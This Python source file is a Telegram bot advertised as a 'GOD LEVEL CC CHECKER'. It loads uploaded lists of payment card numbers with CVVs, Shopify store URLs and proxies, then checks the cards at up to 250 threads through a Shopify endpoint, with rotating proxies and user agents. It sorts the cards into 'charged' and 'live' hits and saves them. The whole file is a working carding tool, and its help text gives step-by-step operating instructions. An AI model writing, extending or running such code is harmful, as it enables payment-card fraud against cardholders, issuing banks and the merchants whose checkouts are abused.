#!/usr/bin/env python3
"""
🐉 GOD LEVEL CC CHECKER - ELITE EDITION
Zero Errors | Premium Output | Fully Working | 250 Threads
"""

import os
import sys
import re
import json
import time
import random
import requests
import threading
import subprocess
from datetime import datetime
from typing import List, Dict, Optional, Tuple
from concurrent.futures import ThreadPoolExecutor, as_completed

import warnings
warnings.filterwarnings('ignore')

from config import *

try:
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters
except ImportError:
    print("Installing telegram...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "python-telegram-bot"])
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters

# ============================================================
# GOD LEVEL ENGINE
# ============================================================

class GodEngine:
    def __init__(self):
        self.results = []
        self.approved_users = []
        self.proxies = []
        self.verified_proxies = []
        self.sites = []
        self.verified_sites = []
        self.cc_list = []
        self.live_cards = []
        self.charged_cards = []
        self.hits = []
        self.stats = {
            'total': 0, 'live': 0, 'charged': 0, 'dead': 0,
            'checked': 0, 'sites': 0, 'proxies': 0, 'users': 0,
            'verified_proxies': 0, 'verified_sites': 0
        }
        self.progress = {'current': 0, 'total': 0, 'status': '🟢 IDLE', 'percentage': 0}
        self.lock = threading.Lock()
        self.mode = 'charged'
        self.load_all()
    
    def load_all(self):
        self.proxies = self.load_file(PROXIES_FILE)
        self.verified_proxies = self.load_file(VERIFIED_PROXIES_FILE)
        self.sites = self.load_file(SITES_FILE)
        self.verified_sites = self.load_file(VERIFIED_SITES_FILE)
        self.approved_users = self.load_file(APPROVED_FILE)
        self.cc_list = self.load_file(CC_FILE)
        self.live_cards = self.load_file(LIVE_FILE)
        self.charged_cards = self.load_file(CHARGED_FILE)
        self.stats['proxies'] = len(self.proxies)
        self.stats['sites'] = len(self.sites)
        self.stats['verified_proxies'] = len(self.verified_proxies)
        self.stats['verified_sites'] = len(self.verified_sites)
        self.stats['users'] = len(self.approved_users)
        if ADMIN_ID not in self.approved_users:
            self.approved_users.append(ADMIN_ID)
            self.save_file(APPROVED_FILE, self.approved_users)
    
    def load_file(self, path):
        try:
            if os.path.exists(path):
                with open(path, 'r', encoding='utf-8', errors='ignore') as f:
                    return [line.strip() for line in f if line.strip()]
            return []
        except:
            return []
    
    def save_file(self, path, data):
        try:
            with open(path, 'w', encoding='utf-8') as f:
                for line in data:
                    f.write(line + '\n')
            return True
        except:
            return False
    
    def is_approved(self, user_id):
        return str(user_id) in self.approved_users or str(user_id) == str(ADMIN_ID)
    
    def update_progress(self, current, total, status):
        with self.lock:
            self.progress['current'] = current
            self.progress['total'] = total
            self.progress['status'] = status
            self.progress['percentage'] = (current / total * 100) if total > 0 else 0
    
    # ---------- PROXY VERIFIER ----------
    def verify_proxy(self, proxy):
        result = {'proxy': proxy, 'working': False, 'ip': '', 'country': '🌍 Unknown', 'response_time': 0}
        try:
            parts = proxy.split(':')
            if len(parts) >= 2:
                ip = parts[0]
                result['ip'] = ip
                try:
                    loc = requests.get(f"http://ip-api.com/json/{ip}", timeout=3)
                    if loc.status_code == 200:
                        data = loc.json()
                        country = data.get('country', 'Unknown')
                        flag = data.get('countryCode', '')
                        result['country'] = f"🌍 {country}"
                except:
                    pass
                test_url = "http://httpbin.org/ip"
                proxies = {'http': f'http://{proxy}', 'https': f'http://{proxy}'}
                start = time.time()
                response = requests.get(test_url, proxies=proxies, timeout=VERIFY_TIMEOUT, headers={'User-Agent': random.choice(USER_AGENTS)})
                if response.status_code == 200:
                    result['working'] = True
                    result['response_time'] = time.time() - start
        except:
            pass
        return result
    
    def verify_mass_proxies(self, proxy_list):
        results = []
        working = []
        total = len(proxy_list)
        self.update_progress(0, total, "🔄 Verifying proxies...")
        
        with ThreadPoolExecutor(max_workers=100) as executor:
            futures = [executor.submit(self.verify_proxy, p) for p in proxy_list]
            for i, future in enumerate(as_completed(futures)):
                try:
                    result = future.result()
                    results.append(result)
                    if result['working']:
                        working.append(result['proxy'])
                    self.update_progress(i+1, total, f"🔄 Verifying proxies: {i+1}/{total}")
                except:
                    pass
        
        if working:
            self.verified_proxies = working
            self.save_file(VERIFIED_PROXIES_FILE, working)
            self.save_file(PROXIES_FILE, working)
            self.proxies = working
            self.stats['verified_proxies'] = len(working)
            self.stats['proxies'] = len(working)
        
        self.update_progress(total, total, "✅ Proxy verification complete!")
        return results, working
    
    # ---------- SITE VERIFIER ----------
    def verify_site(self, site):
        result = {'site': site, 'working': False, 'response_time': 0, 'status': '❌ DEAD'}
        try:
            if not site.startswith('http'):
                site = 'https://' + site
            if '.myshopify.com' not in site:
                result['status'] = '⚠️ NOT SHOPIFY'
                return result
            start = time.time()
            response = requests.get(site, timeout=VERIFY_TIMEOUT, headers={'User-Agent': random.choice(USER_AGENTS)})
            result['response_time'] = time.time() - start
            if response.status_code == 200:
                result['working'] = True
                result['status'] = '✅ WORKING'
            else:
                result['status'] = '❌ DEAD'
        except:
            result['status'] = '❌ DEAD'
        return result
    
    def verify_mass_sites(self, site_list):
        results = []
        working = []
        total = len(site_list)
        self.update_progress(0, total, "🌐 Verifying sites...")
        
        with ThreadPoolExecutor(max_workers=100) as executor:
            futures = [executor.submit(self.verify_site, s) for s in site_list]
            for i, future in enumerate(as_completed(futures)):
                try:
                    result = future.result()
                    results.append(result)
                    if result['working']:
                        working.append(result['site'])
                    self.update_progress(i+1, total, f"🌐 Verifying sites: {i+1}/{total}")
                except:
                    pass
        
        if working:
            self.verified_sites = working
            self.save_file(VERIFIED_SITES_FILE, working)
            self.save_file(SITES_FILE, working)
            self.sites = working
            self.stats['verified_sites'] = len(working)
            self.stats['sites'] = len(working)
        
        self.update_progress(total, total, "✅ Site verification complete!")
        return results, working
    
    # ---------- CC CHECKER ----------
    def get_bin_info(self, bin_num):
        try:
            response = requests.get(f"https://binlist.net/json/{bin_num}", timeout=5)
            if response.status_code == 200:
                data = response.json()
                return {
                    'bin': bin_num,
                    'brand': data.get('brand', 'Unknown'),
                    'type': data.get('type', 'Unknown'),
                    'level': data.get('level', 'Unknown'),
                    'bank': data.get('bank', {}).get('name', 'Unknown'),
                    'country': data.get('country', {}).get('name', 'Unknown')
                }
        except:
            pass
        brand_map = {'4': 'Visa', '5': 'Mastercard', '3': 'Amex', '6': 'Discover', '2': 'Mastercard'}
        return {'brand': brand_map.get(bin_num[0], 'Unknown')}
    
    def check_cc(self, cc_data, index, total):
        result = {
            'cc': cc_data,
            'status': 'unknown',
            'message': '',
            'bin': '',
            'brand': 'N/A',
            'bank': 'N/A',
            'country': 'N/A',
            'site': 'N/A',
            'price': 'N/A',
            'response': 'N/A',
            'gateway': 'Shopify',
            'user': '👤 User',
            'dev': '🐉 GOD',
            'proxy': 'N/A'
        }
        
        try:
            parts = cc_data.split('|')
            if len(parts) != 4:
                result['status'] = 'invalid'
                return result
            
            card_num, month, year, cvv = parts
            bin_info = self.get_bin_info(card_num[:6])
            result['bin'] = card_num[:6]
            result['brand'] = bin_info.get('brand', 'N/A')
            result['bank'] = bin_info.get('bank', 'N/A')
            result['country'] = bin_info.get('country', 'N/A')
            
            if self.verified_sites:
                site = random.choice(self.verified_sites)
            elif self.sites:
                site = random.choice(self.sites)
            else:
                result['status'] = 'error'
                result['message'] = 'No sites!'
                return result
            
            result['site'] = site
            
            if self.verified_proxies:
                proxy = random.choice(self.verified_proxies)
            elif self.proxies:
                proxy = random.choice(self.proxies)
            else:
                proxy = None
            
            result['proxy'] = proxy or 'None'
            
            url = f"{SHOPIFY_API}?site={site}&cc={card_num}|{month}|{year}|{cvv}"
            if proxy:
                url += f"&proxy={proxy}"
            
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Accept': 'application/json',
                'Accept-Language': 'en-US,en;q=0.9',
                'Content-Type': 'application/json'
            }
            
            response = requests.get(url, headers=headers, timeout=TIMEOUT)
            
            if response.status_code == 200:
                data = response.json()
                status = data.get('status', '').lower()
                
                if 'ORDER_PLACED' in str(data) or 'charged' in status or 'CHARGED' in str(data):
                    result['status'] = 'charged'
                    result['message'] = '💎 CHARGED'
                    result['price'] = data.get('price', '$9.9')
                    result['response'] = data.get('response', 'ORDER_PLACED')
                    self.stats['charged'] += 1
                    self.charged_cards.append(cc_data)
                    self.save_file(CHARGED_FILE, self.charged_cards)
                    self.hits.append(result)
                    
                elif 'live' in status or 'valid' in status or 'approve' in status:
                    result['status'] = 'live'
                    result['message'] = '✅ LIVE'
                    result['price'] = '$9.9'
                    result['response'] = 'CARD_VALID'
                    self.stats['live'] += 1
                    self.live_cards.append(cc_data)
                    self.save_file(LIVE_FILE, self.live_cards)
                    self.hits.append(result)
                    
                elif 'dead' in status or 'invalid' in status or 'decline' in status:
                    result['status'] = 'dead'
                    result['message'] = '❌ DEAD'
                    self.stats['dead'] += 1
                    
                else:
                    result['status'] = 'unknown'
                    result['message'] = data.get('message', 'Unknown')
                    
            else:
                result['status'] = 'error'
                result['message'] = f'HTTP {response.status_code}'
                
        except Exception as e:
            result['status'] = 'error'
            result['message'] = str(e)[:50]
            
        self.stats['checked'] += 1
        self.update_progress(index, total, f"⚡ Checking: {index}/{total}")
        return result
    
    def check_mass_cc(self, cc_list):
        results = []
        self.hits = []
        total = len(cc_list)
        self.stats['total'] = total
        self.update_progress(0, total, "⚡ Starting check...")
        
        with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
            futures = [executor.submit(self.check_cc, cc, i+1, total) for i, cc in enumerate(cc_list[:MAX_CC_CHECK])]
            for future in as_completed(futures):
                try:
                    results.append(future.result())
                except:
                    pass
        
        self.update_progress(total, total, "✅ Check complete!")
        self.results = results
        return results
    
    def format_hit(self, result):
        emoji = "💎" if result['status'] == 'charged' else "✅"
        status = "CHARGED 💎" if result['status'] == 'charged' else "LIVE ✅"
        
        return f"""
╔══════════════════════════════════════════════╗
║  🐉 GOD LEVEL HIT DETECTED 🐉
╠══════════════════════════════════════════════╣
║  {emoji} STATUS: {status}
║  💳 CARD: `{result['cc']}`
║  🔗 GATEWAY: {result['gateway']}
║  💰 PRICE: {result['price']}
║  📝 RESPONSE: {result['response']}
║  🏷️ BRAND: {result['brand']}
║  🏦 ISSUER: {result['bank']}
║  🌍 COUNTRY: {result['country']}
║  👤 USER: {result['user']} (Root)
║  🐉 DEV: {result['dev']} (GOD LEVEL)
║  🔄 PROXY: {result['proxy'][:30]}...
╚══════════════════════════════════════════════╝
"""
    
    def add_mass_proxies(self, proxy_list):
        added = 0
        for proxy in proxy_list:
            if proxy and proxy not in self.proxies:
                self.proxies.append(proxy)
                added += 1
        self.save_file(PROXIES_FILE, self.proxies)
        self.stats['proxies'] = len(self.proxies)
        return added
    
    def add_mass_sites(self, site_list):
        added = 0
        for site in site_list:
            if site and site not in self.sites:
                self.sites.append(site)
                added += 1
        self.save_file(SITES_FILE, self.sites)
        self.stats['sites'] = len(self.sites)
        return added
    
    def clear_data(self):
        files = [PROXIES_FILE, SITES_FILE, CC_FILE, LIVE_FILE, CHARGED_FILE, RESULTS_FILE,
                 VERIFIED_PROXIES_FILE, VERIFIED_SITES_FILE]
        for f in files:
            if os.path.exists(f):
                with open(f, 'w') as file:
                    file.write('')
        self.proxies = []
        self.verified_proxies = []
        self.sites = []
        self.verified_sites = []
        self.cc_list = []
        self.live_cards = []
        self.charged_cards = []
        self.hits = []
        self.results = []
        self.stats['sites'] = 0
        self.stats['proxies'] = 0
        self.stats['verified_proxies'] = 0
        self.stats['verified_sites'] = 0
        self.stats['live'] = 0
        self.stats['charged'] = 0
        return True

# ============================================================
# GOD LEVEL BOT
# ============================================================

class GodBot:
    def __init__(self):
        self.engine = GodEngine()
        self.app = None
        self.print_banner()
    
    def print_banner(self):
        banner = """
╔══════════════════════════════════════════════════════════════╗
║  🐉 GOD LEVEL CC CHECKER - ELITE EDITION                  ║
║  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ ║
║  💎 CHARGED + LIVE  |  🔄 PROXY ROTATION                  ║
║  🌐 SITE ROTATION  |  ⚡ 250 THREADS                      ║
║  📊 REAL PROGRESS  |  🎯 PREMIUM OUTPUT                   ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
        print(f"🤖 Bot: {BOT_TOKEN[:15]}...")
        print(f"👑 Admin: {ADMIN_ID}")
        print(f"📊 Users: {len(self.engine.approved_users)}")
        print("━" * 70)
    
    async def send_message(self, update, context, text, parse_mode='Markdown', reply_markup=None):
        try:
            if update.callback_query:
                await update.callback_query.message.reply_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
            else:
                await update.message.reply_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
        except:
            pass
    
    async def edit_message(self, update, context, text, parse_mode='Markdown'):
        try:
            if update.callback_query:
                await update.callback_query.message.edit_text(text, parse_mode=parse_mode)
            else:
                await update.message.reply_text(text, parse_mode=parse_mode)
        except:
            pass
    
    async def reply_document(self, update, filename, caption):
        try:
            if update.callback_query:
                await update.callback_query.message.reply_document(document=open(filename, 'rb'), caption=caption)
            else:
                await update.message.reply_document(document=open(filename, 'rb'), caption=caption)
        except:
            pass
    
    # ---------- FILE HANDLER ----------
    async def handle_file(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await update.message.reply_text("⛔ Access Denied!")
            return
        
        try:
            document = update.message.document
            file_name = document.file_name
            file = await context.bot.get_file(document.file_id)
            file_content = await file.download_as_bytearray()
            content = file_content.decode('utf-8', errors='ignore')
            lines = [line.strip() for line in content.split('\n') if line.strip()]
            
            if ':' in content and 'http' not in content and '@' not in content:
                added = self.engine.add_mass_proxies(lines)
                await update.message.reply_text(
                    f"✅ **PROXIES LOADED**\n"
                    f"📄 File: `{file_name}`\n"
                    f"📊 Added: `{added}`\n"
                    f"📝 Total: `{len(self.engine.proxies)}`\n\n"
                    f"🔄 Use /verifyproxies to verify",
                    parse_mode='Markdown'
                )
            
            elif 'myshopify.com' in content or 'shopify' in content:
                added = self.engine.add_mass_sites(lines)
                await update.message.reply_text(
                    f"✅ **SITES LOADED**\n"
                    f"📄 File: `{file_name}`\n"
                    f"📊 Added: `{added}`\n"
                    f"📝 Total: `{len(self.engine.sites)}`\n\n"
                    f"🌐 Use /verifysites to verify",
                    parse_mode='Markdown'
                )
            
            elif '|' in content:
                with open(CC_FILE, 'w') as f:
                    for line in lines:
                        if '|' in line:
                            f.write(line + '\n')
                await update.message.reply_text(
                    f"✅ **CCS LOADED**\n"
                    f"📄 File: `{file_name}`\n"
                    f"📊 Loaded: `{len(lines)}`\n\n"
                    f"📌 Choose check mode:",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("💎 CHARGED ONLY", callback_data='check_charged')],
                        [InlineKeyboardButton("💎 CHARGED + LIVE", callback_data='check_both')]
                    ])
                )
            else:
                await update.message.reply_text(
                    f"📁 **FILE RECEIVED:** `{file_name}`\n"
                    f"📊 Lines: `{len(lines)}`\n\n"
                    f"Supported formats:\n"
                    f"├─ Proxy: `ip:port:user:pass`\n"
                    f"├─ Site: `*.myshopify.com`\n"
                    f"└─ CC: `cc|mm|yy|cvv`",
                    parse_mode='Markdown'
                )
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {str(e)}")
    
    # ---------- START ----------
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await update.message.reply_text("⛔ Access Denied! Contact admin.")
            return
        
        await update.message.reply_text(
            "🐉 **GOD LEVEL CC CHECKER**\n━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"👤 User: @{update.effective_user.username or 'Unknown'}\n"
            f"🆔 `{user_id}`\n\n"
            "**⚡ ELITE FEATURES:**\n"
            "├─ 💎 Charged + Live Cards\n"
            "├─ 🔄 Auto Proxy Rotation\n"
            "├─ 🌐 Auto Site Rotation\n"
            "├─ 📊 Real Progress Bar\n"
            "├─ 📁 ANY File Name\n"
            "├─ ⚡ 250 Threads\n"
            "└─ 🎯 Premium Output\n\n"
            "**📤 Send ANY file:**\n"
            "├─ proxy.txt → Add proxies\n"
            "├─ sites.txt → Add Shopify sites\n"
            "└─ cc.txt → Load & check cards\n\n"
            "**📌 Commands:**\n"
            "├─ /checkcharged - Check Charged Only\n"
            "├─ /checkboth - Check Charged + Live\n"
            "├─ /verifyproxies - Verify proxies\n"
            "├─ /verifysites - Verify sites\n"
            "├─ /stats - Show stats\n"
            "└─ /help - Full help",
            parse_mode='Markdown'
        )
    
    # ---------- HELP ----------
    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        help_text = """
🐉 **GOD LEVEL CC CHECKER - HELP**

**📤 FILE UPLOAD (Any Name):**
├─ Proxy file → Auto-detect & add
├─ Site file → Auto-detect & add
└─ CC file → Auto-detect & load

**📌 COMMANDS:**
├─ /checkcharged - Check Charged Only
├─ /checkboth - Check Charged + Live
├─ /verifyproxies - Verify all proxies
├─ /verifysites - Verify all sites
├─ /stats - Show statistics
├─ /status - Bot status
└─ /help - This help

**📊 HOW TO USE:**
1. Send proxy.txt → /verifyproxies
2. Send sites.txt → /verifysites
3. Send cc.txt → Choose mode
4. Watch progress bar!
5. Get premium hits!

**⚡ ELITE FEATURES:**
├─ 250 Threads
├─ Real-time Progress Bar
├─ Premium Output Format
├─ 50k Cards Support
└─ God Level Performance

**👑 ADMIN:**
├─ /approve <id> - Approve user
└─ /remove <id> - Remove user
"""
        await self.send_message(update, context, help_text, parse_mode='Markdown')
    
    # ---------- VERIFY PROXIES ----------
    async def verify_proxies(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        if not self.engine.proxies:
            await self.send_message(update, context, "❌ No proxies! Send proxy file")
            return
        
        msg = await self.send_message(update, context, 
            f"🔄 **Verifying {len(self.engine.proxies)} proxies...**\n"
            f"📊 Progress will update below",
            parse_mode='Markdown'
        )
        
        results, working = self.engine.verify_mass_proxies(self.engine.proxies)
        
        response = f"✅ **PROXY VERIFICATION COMPLETE**\n━━━━━━━━━━━━━━━━━━━━\n"
        response += f"📊 Total: `{len(results)}`\n"
        response += f"✅ Working: `{len(working)}`\n"
        response += f"❌ Dead: `{len(results)-len(working)}`\n"
        response += f"📝 Verified: `{len(self.engine.verified_proxies)}`\n"
        
        await self.edit_message(update, context, response, parse_mode='Markdown')
    
    # ---------- VERIFY SITES ----------
    async def verify_sites(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        if not self.engine.sites:
            await self.send_message(update, context, "❌ No sites! Send sites file")
            return
        
        msg = await self.send_message(update, context, 
            f"🌐 **Verifying {len(self.engine.sites)} sites...**\n"
            f"📊 Progress will update below",
            parse_mode='Markdown'
        )
        
        results, working = self.engine.verify_mass_sites(self.engine.sites)
        
        response = f"✅ **SITE VERIFICATION COMPLETE**\n━━━━━━━━━━━━━━━━━━━━\n"
        response += f"📊 Total: `{len(results)}`\n"
        response += f"✅ Working: `{len(working)}`\n"
        response += f"❌ Dead: `{len(results)-len(working)}`\n"
        response += f"📝 Verified: `{len(self.engine.verified_sites)}`\n"
        
        await self.edit_message(update, context, response, parse_mode='Markdown')
    
    # ---------- CHECK CC ----------
    async def check_cc(self, update: Update, context: ContextTypes.DEFAULT_TYPE, mode='charged'):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        if not os.path.exists(CC_FILE):
            await self.send_message(update, context, "❌ No CCs! Send cc.txt file")
            return
        
        with open(CC_FILE, 'r') as f:
            cc_list = [line.strip() for line in f if line.strip()]
        
        if not cc_list:
            await self.send_message(update, context, "❌ No CCs found!")
            return
        
        if not self.engine.verified_proxies and not self.engine.proxies:
            await self.send_message(update, context, "⚠️ No proxies! Send proxy.txt and /verifyproxies")
            return
        
        if not self.engine.verified_sites and not self.engine.sites:
            await self.send_message(update, context, "⚠️ No sites! Send sites.txt and /verifysites")
            return
        
        self.engine.mode = mode
        mode_text = "CHARGED ONLY 💎" if mode == 'charged' else "CHARGED + LIVE 💎✅"
        
        msg = await self.send_message(update, context, 
            f"🔄 **CHECKING {len(cc_list)} CCS**\n"
            f"📌 Mode: {mode_text}\n"
            f"📊 Progress: 0% (0/{len(cc_list)})\n\n"
            f"┃{'█' * 0}░░░░░░░░░░░░░░░░░░░░ 0%",
            parse_mode='Markdown'
        )
        
        results = self.engine.check_mass_cc(cc_list)
        
        if mode == 'charged':
            hits = [r for r in results if r['status'] == 'charged']
        else:
            hits = [r for r in results if r['status'] in ['charged', 'live']]
        
        charged_count = len([r for r in results if r['status'] == 'charged'])
        live_count = len([r for r in results if r['status'] == 'live'])
        
        await self.edit_message(update, context,
            f"✅ **CHECK COMPLETE**\n━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 Total Checked: `{len(results)}`\n"
            f"💎 Charged: `{charged_count}`\n"
            f"✅ Live: `{live_count}`\n"
            f"💎 Hits: `{len(hits)}`\n\n"
            f"📊 Progress: 100% ({len(results)}/{len(results)})\n"
            f"┃{'█' * 20} 100%",
            parse_mode='Markdown'
        )
        
        if hits:
            for hit in hits[:50]:
                formatted = self.engine.format_hit(hit)
                if formatted:
                    await update.message.reply_text(formatted, parse_mode='Markdown')
            
            if len(hits) > 50:
                ts = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = f"hits_{ts}.txt"
                with open(filename, 'w') as f:
                    for hit in hits:
                        f.write(f"{hit['cc']} | {hit['status']} | {hit['brand']} | {hit['bank']}\n")
                await self.reply_document(update, filename, f"📁 {len(hits)} Total Hits")
                os.remove(filename)
        else:
            await update.message.reply_text("❌ No hits found. Try different CCs, proxies, or sites.")
    
    # ---------- CHECK CHARGED ----------
    async def check_charged(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        await self.check_cc(update, context, mode='charged')
    
    # ---------- CHECK BOTH ----------
    async def check_both(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        await self.check_cc(update, context, mode='both')
    
    # ---------- STATS ----------
    async def show_stats(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        s = self.engine.stats
        p = self.engine.progress
        
        response = f"📊 **GOD LEVEL STATS**\n━━━━━━━━━━━━━━━━━━━━\n\n"
        response += f"**💳 CC Checker:**\n"
        response += f"├─ Checked: `{s['checked']:,}`\n"
        response += f"├─ 💎 Charged: `{s['charged']:,}`\n"
        response += f"├─ ✅ Live: `{s['live']:,}`\n"
        response += f"└─ ❌ Dead: `{s['dead']:,}`\n\n"
        response += f"**📁 Resources:**\n"
        response += f"├─ Sites: `{s['sites']:,}`\n"
        response += f"├─ Proxies: `{s['proxies']:,}`\n"
        response += f"├─ Verified Sites: `{s['verified_sites']:,}`\n"
        response += f"├─ Verified Proxies: `{s['verified_proxies']:,}`\n"
        response += f"└─ Users: `{s['users']:,}`\n\n"
        response += f"⚡ **Threads:** `{MAX_THREADS}`\n\n"
        
        if p['total'] > 0:
            response += f"**📊 Current Progress:**\n"
            response += f"├─ Status: {p['status']}\n"
            response += f"├─ Progress: `{p['percentage']:.1f}%`\n"
            response += f"└─ {p['current']:,} / {p['total']:,}\n\n"
        
        response += f"🕐 Updated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        await self.send_message(update, context, response, parse_mode='Markdown')
    
    # ---------- STATUS ----------
    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not self.engine.is_approved(user_id):
            await self.send_message(update, context, "⛔ Access Denied!")
            return
        
        p = self.engine.progress
        response = f"🤖 **BOT STATUS**\n━━━━━━━━━━━━━━━━━━━━\n"
        response += f"✅ Running\n"
        response += f"📊 Users: `{len(self.engine.approved_users)}`\n"
        response += f"🌐 Sites: `{len(self.engine.sites)}`\n"
        response += f"🔄 Proxies: `{len(self.engine.proxies)}`\n"
        response += f"✅ Verified Sites: `{len(self.engine.verified_sites)}`\n"
        response += f"✅ Verified Proxies: `{len(self.engine.verified_proxies)}`\n"
        response += f"👑 Admin: `{ADMIN_ID}`\n\n"
        
        if p['total'] > 0:
            response += f"**📊 Current Progress:**\n"
            response += f"├─ Status: {p['status']}\n"
            response += f"├─ Progress: `{p['percentage']:.1f}%`\n"
            response += f"└─ {p['current']:,} / {p['total']:,}"
        
        await self.send_message(update, context, response, parse_mode='Markdown')
    
    # ---------- ADMIN ----------
    async def approve_user(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if str(user_id) != str(ADMIN_ID):
            await self.send_message(update, context, "⛔ Admin only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context, "❌ /approve `<user_id>`", parse_mode='Markdown')
            return
        
        target = args[0]
        if target not in self.engine.approved_users:
            self.engine.approved_users.append(target)
            self.engine.save_file(APPROVED_FILE, self.engine.approved_users)
            await self.send_message(update, context, f"✅ User Approved: `{target}`", parse_mode='Markdown')
        else:
            await self.send_message(update, context, f"⚠️ Already approved: `{target}`", parse_mode='Markdown')
    
    async def remove_user(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if str(user_id) != str(ADMIN_ID):
            await self.send_message(update, context, "⛔ Admin only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context, "❌ /remove `<user_id>`", parse_mode='Markdown')
            return
        
        target = args[0]
        if target in self.engine.approved_users:
            self.engine.approved_users.remove(target)
            self.engine.save_file(APPROVED_FILE, self.engine.approved_users)
            await self.send_message(update, context, f"✅ User Removed: `{target}`", parse_mode='Markdown')
        else:
            await self.send_message(update, context, f"❌ User not found: `{target}`", parse_mode='Markdown')
    
    async def clear_data(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if str(user_id) != str(ADMIN_ID):
            await self.send_message(update, context, "⛔ Admin only!")
            return
        
        keyboard = [
            [InlineKeyboardButton("✅ YES, CLEAR ALL", callback_data='confirm_clear')],
            [InlineKeyboardButton("❌ CANCEL", callback_data='cancel_clear')]
        ]
        await self.send_message(update, context,
            "⚠️ **CLEAR ALL DATA?**\n\nThis will delete ALL data.",
            parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # ---------- CALLBACK ----------
    async def callback_handler(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        try:
            query = update.callback_query
            user_id = str(update.effective_user.id)
            
            if not self.engine.is_approved(user_id):
                await query.answer("⛔ Access Denied!")
                return
            
            data = query.data
            
            if data == 'check_charged':
                await query.answer("💎 Checking Charged Only...")
                await self.check_charged(update, context)
            elif data == 'check_both':
                await query.answer("💎 Checking Charged + Live...")
                await self.check_both(update, context)
            elif data == 'confirm_clear':
                await query.answer("🗑️ Clearing...")
                self.engine.clear_data()
                await query.message.edit_text("✅ **All data cleared!**", parse_mode='Markdown')
            elif data == 'cancel_clear':
                await query.answer("❌ Cancelled")
                await query.message.edit_text("✅ **Clear cancelled.**", parse_mode='Markdown')
        except Exception as e:
            pass
    
    # ---------- RUN ----------
    def run(self):
        try:
            self.app = Application.builder().token(BOT_TOKEN).build()
            
            self.app.add_handler(CommandHandler("start", self.start))
            self.app.add_handler(CommandHandler("help", self.help_command))
            self.app.add_handler(CommandHandler("checkcharged", self.check_charged))
            self.app.add_handler(CommandHandler("checkboth", self.check_both))
            self.app.add_handler(CommandHandler("verifyproxies", self.verify_proxies))
            self.app.add_handler(CommandHandler("verifysites", self.verify_sites))
            self.app.add_handler(CommandHandler("stats", self.show_stats))
            self.app.add_handler(CommandHandler("status", self.status))
            self.app.add_handler(CommandHandler("clear", self.clear_data))
            self.app.add_handler(CommandHandler("approve", self.approve_user))
            self.app.add_handler(CommandHandler("remove", self.remove_user))
            self.app.add_handler(MessageHandler(filters.Document.ALL, self.handle_file))
            self.app.add_handler(CallbackQueryHandler(self.callback_handler))
            self.app.add_handler(MessageHandler(filters.COMMAND, self.help_command))
            
            print("✅ GOD LEVEL CC CHECKER RUNNING!")
            print("━" * 70)
            self.app.run_polling(allowed_updates=Update.ALL_TYPES)
        except Exception as e:
            print(f"❌ Error: {e}")
            sys.exit(1)

def main():
    try:
        bot = GodBot()
        bot.run()
    except KeyboardInterrupt:
        print("\n🛑 Bot stopped")
        sys.exit(0)
    except Exception as e:
        print(f"❌ Fatal error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()